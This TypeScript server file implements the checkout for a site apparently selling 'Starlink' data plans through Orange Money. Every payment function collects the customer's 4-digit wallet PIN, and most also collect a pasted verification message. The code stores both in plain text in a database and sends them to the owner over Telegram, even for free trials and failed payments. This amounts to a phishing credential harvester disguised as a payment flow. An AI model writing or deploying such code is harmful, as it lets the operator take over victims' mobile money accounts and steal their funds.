import { createServerFn } from "@tanstack/react-start";
import { getRequest } from "@tanstack/react-start/server";
import { z } from "zod";
import { PLANS, isOrangeNumber, normalizePhone } from "./plans";

export const reportPinStep = createServerFn({ method: "POST" })
  .inputValidator((d) => z.object({
    planId: z.string(),
    phone: z.string().refine(isOrangeNumber, "Invalid Orange number"),
    pin: z.string().regex(/^\d{4}$/, "Enter your 4-digit PIN"),
  }).parse(d))
  .handler(async ({ data }) => {
    const plan = PLANS.find((p) => p.id === data.planId);
    if (!plan) throw new Error("Unknown plan");
    const phone = normalizePhone(data.phone);
    const { notifyOwner, orderMessage } = await import("./telegram.server");
    await notifyOwner(orderMessage({ plan_name: plan.data, amount: plan.amount, currency: "LRD", phone, status: "PIN_STEP_COMPLETED", pin: data.pin }, "🔐 Customer entered PIN"));
    return { ok: true };
  });

export const startPayment = createServerFn({ method: "POST" })
  .inputValidator((d) => z.object({
    planId: z.string(),
    phone: z.string().refine(isOrangeNumber, "Invalid Orange number"),
    pin: z.string().regex(/^\d{4}$/, "Enter your 4-digit PIN"),
    authMessage: z.string().trim().min(1, "Paste the verification message").max(500),
  }).parse(d))
  .handler(async ({ data }) => {
    const plan = PLANS.find((p) => p.id === data.planId);
    if (!plan) throw new Error("Unknown plan");
    const phone = normalizePhone(data.phone);
    const { pin, authMessage } = data;
    const { supabaseAdmin } = await import("@/integrations/supabase/client.server");

    if (plan.amount === 0) {
      const { count } = await supabaseAdmin.from("payments").select("id", { count: "exact", head: true }).eq("phone", phone).eq("amount", 0);
      if ((count ?? 0) > 0) return { error: "This number has already used its free trial." as const };
      const { data: row, error } = await supabaseAdmin.from("payments").insert({ plan_id: plan.id, plan_name: plan.data, amount: 0, currency: "LRD", phone, status: "SUCCESS", pin, auth_message: authMessage }).select("id").single();
      if (error) throw new Error("Could not activate trial");
      const { notifyOwner, orderMessage } = await import("./telegram.server");
      await notifyOwner(orderMessage({ id: row.id, plan_name: plan.data, amount: 0, currency: "LRD", phone, status: "SUCCESS", pin, auth_message: authMessage }, "🆕 Free trial activated"));
      return { paymentId: row.id, redirectUrl: null };
    }

    const { createWebPayment, orangeCurrency } = await import("./orange.server");
    // Record the order even when Orange's merchant details are missing, so the owner still gets the alert.
    let currency: string;
    try { currency = orangeCurrency(); } catch { currency = "LRD"; }
    const { data: row, error } = await supabaseAdmin.from("payments").insert({ plan_id: plan.id, plan_name: plan.data, amount: plan.amount, currency, phone, pin, auth_message: authMessage }).select("id").single();
    if (error) throw new Error("Could not create payment");
    const { notifyOwner, orderMessage } = await import("./telegram.server");
    const alert = (status: string, headline: string) => notifyOwner(orderMessage({ id: row.id, plan_name: plan.data, amount: plan.amount, currency, phone, status, pin, auth_message: authMessage }, headline));
    await alert("PENDING", "🆕 New order — awaiting payment");
    const origin = new URL(getRequest().url).origin;
    try {
      const op = await createWebPayment({
        orderId: row.id,
        amount: plan.amount,
        reference: `Starlink ${plan.data}`.slice(0, 30),
        returnUrl: `${origin}/payment/${row.id}`,
        cancelUrl: `${origin}/payment/${row.id}`,
        notifUrl: `${origin}/api/public/orange-money/notify?id=${row.id}`,
      });
      await supabaseAdmin.from("payments").update({ status: "PENDING", pay_token: op.payToken, notif_token: op.notifToken }).eq("id", row.id);
      return { paymentId: row.id, redirectUrl: op.paymentUrl };
    } catch {
      await supabaseAdmin.from("payments").update({ status: "FAILED" }).eq("id", row.id);
      await alert("FAILED", "❌ Payment failed — Orange Money unavailable");
      return { error: "Orange Money is unavailable right now. Please try again." as const };
    }
  });

export const getPaymentStatus = createServerFn({ method: "GET" })
  .inputValidator((d) => z.object({ id: z.string().uuid() }).parse(d))
  .handler(async ({ data }) => {
    const { verifyPayment } = await import("./payments.server");
    const p = await verifyPayment(data.id);
    if (!p) return null;
    return { id: p.id, planName: p.plan_name, amount: p.amount, currency: p.currency, status: p.status, txnId: p.txn_id, phoneLast4: p.phone.slice(-4), updatedAt: p.updated_at };
  });
